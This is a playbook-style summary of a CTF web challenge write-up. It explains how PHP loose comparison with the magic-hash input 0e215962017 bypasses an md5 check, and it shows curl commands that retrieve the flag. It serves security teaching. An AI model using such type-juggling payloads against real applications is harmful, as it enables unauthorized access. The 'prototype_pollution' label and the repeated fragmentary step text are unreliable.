# Confuse me

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C4FC540D755F0645`
> Repository: AnouarVision/ctf-writeups
> Original path: Olicyber/OIC/Web Security/10 - ConfuseMe/writeup-en.md
> Source: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/Olicyber/OIC/Web%20Security/10%20-%20ConfuseMe/writeup-en.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `prototype_pollution`
**Platform:** Unknown
**Difficulty:** 

## Description

You can try to confuse me, but I'm sorry, you're not the right type for me. The hint is already in the text: "not the right type" → type juggling.

## Concept

By accessing ?s the site exposes its PHP code: The condition to satisfy is:

## Objective

Reproduce the documented solution for Confuse me and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step 1 — Source Code Analysis
- Step 1 — Source Code Analysis (command 2)
- Step 3 — Magic Hash
- Step 4 — Exploit

## Tools

curl, strings

## Phases

### exploitation: Step 1 — Source Code Analysis

By accessing ?s the site exposes its PHP code: The condition to satisfy is:

```php
if (isset($_GET['input'])) {
  $user_input = $_GET['input'];
  if ($user_input == substr(md5($user_input), 0, 24)) {
    echo "Ce l'hai fatta! Ecco la flag: $flag";
  } else {
    echo "Nope nope nope";
  }
}
```

### exploitation: Step 1 — Source Code Analysis (command 2)

By accessing ?s the site exposes its PHP code: The condition to satisfy is:

Documented artifact:
input == first 24 characters of md5(input)

### analysis: Step 3 — Magic Hash

There is a known input that satisfies exactly this condition: The input starts with 0e followed only by digits → PHP interprets it as 0 The first 24 characters of the md5 are 0e291242476940776845150 → also 0e + digits → PHP interprets them as 0 The comparison becomes 0 == 0 → true

Documented artifact:
input  = "0e215962017"
md5    = "0e291242476940776845150308577824"

### exploitation: Step 4 — Exploit

With the curl command is sufficient: To extract only the flag: Output:

```bash
curl -s "http://confuse-me.challs.olicyber.it/?input=0e215962017"
```

### exploitation: Step 4 — Exploit (command 2)

With the curl command is sufficient: To extract only the flag: Output:

```bash
curl -s "http://confuse-me.challs.olicyber.it/?input=0e215962017" \
  | grep -oP 'flag\{[^}]+\}'
```

### exploitation: Step 4 — Exploit (command 3)

With the curl command is sufficient: To extract only the flag: Output:

Documented artifact:
flag{...}

## Source

- Repository: `AnouarVision/ctf-writeups`
- Path: `Olicyber/OIC/Web Security/10 - ConfuseMe/writeup-en.md`
- Commit: `dff6609cbff33e8f116a5157790641860c4357a0`
- URL: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/Olicyber/OIC/Web%20Security/10%20-%20ConfuseMe/writeup-en.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
